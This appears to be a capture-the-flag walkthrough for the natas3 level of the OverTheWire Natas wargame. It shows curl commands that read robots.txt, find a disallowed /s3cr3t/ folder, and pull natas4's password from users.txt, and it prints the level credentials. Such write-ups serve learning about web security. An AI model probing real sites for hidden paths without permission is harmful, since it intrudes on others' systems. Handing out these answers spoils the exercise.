# How to solve
Run a curl on thw website and it talks about Google, so the hint it gives is about the web crawlers, and which file gets a say about that? `robots.txt`, so after locating the file, you will see the Disallow directive and you search for that folder too, and the resides the `user.txt` file with the password in it
# Commands used
``` shell
./scripts/curl_script.sh 3 K30JrSRHzjxq3paUQuwozY4MNvmNFyhI robots.txt
```

and the output is:
``` txt
User-agent: *
Disallow: /s3cr3t/
```

so after that you search for that folder:
``` shell
./scripts/curl_script.sh 3 K30JrSRHzjxq3paUQuwozY4MNvmNFyhI s3cr3t/
```

and the output is:
``` html
<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.01//EN" "http://www.w3.org/TR/html4/strict.dtd">
<html>
 <head>
  <title>Index of /s3cr3t</title>
 </head>
 <body>
<h1>Index of /s3cr3t</h1>
  <table>
   <tr><th valign="top"><img src="/icons/blank.gif" alt="[ICO]"></th><th><a href="?C=N;O=D">Name</a></th><th><a href="?C=M;O=A">Last modified</a></th><th><a href="?C=S;O=A">Size</a></th><th><a href="?C=D;O=A">Description</a></th></tr>
   <tr><th colspan="5"><hr></th></tr>
<tr><td valign="top"><img src="/icons/back.gif" alt="[PARENTDIR]"></td><td><a href="/">Parent Directory</a></td><td>&nbsp;</td><td align="right">  - </td><td>&nbsp;</td></tr>
<tr><td valign="top"><img src="/icons/text.gif" alt="[TXT]"></td><td><a href="users.txt">users.txt</a></td><td align="right">2026-10-25 13:23  </td><td align="right"> 40 </td><td>&nbsp;</td></tr>
   <tr><th colspan="5"><hr></th></tr>
</table>
<address>Apache/2.4.66 (Ubuntu) Server at natas3.natas.labs.overthewire.org Port 80</address>
</body></html>
```

so you go after the `users.txt` file content:
``` shell
./scripts/curl_script.sh 3 K30JrSRHzjxq3paUQuwozY4MNvmNFyhI s3cr3t/users.txt
```

and the final output is:

``` txt
natas4:JDrPnuZAKyl6MkiqQGFIddrqpvgOASth
```
# Password for the next level
JDrPnuZAKyl6MkiqQGFIddrqpvgOASth
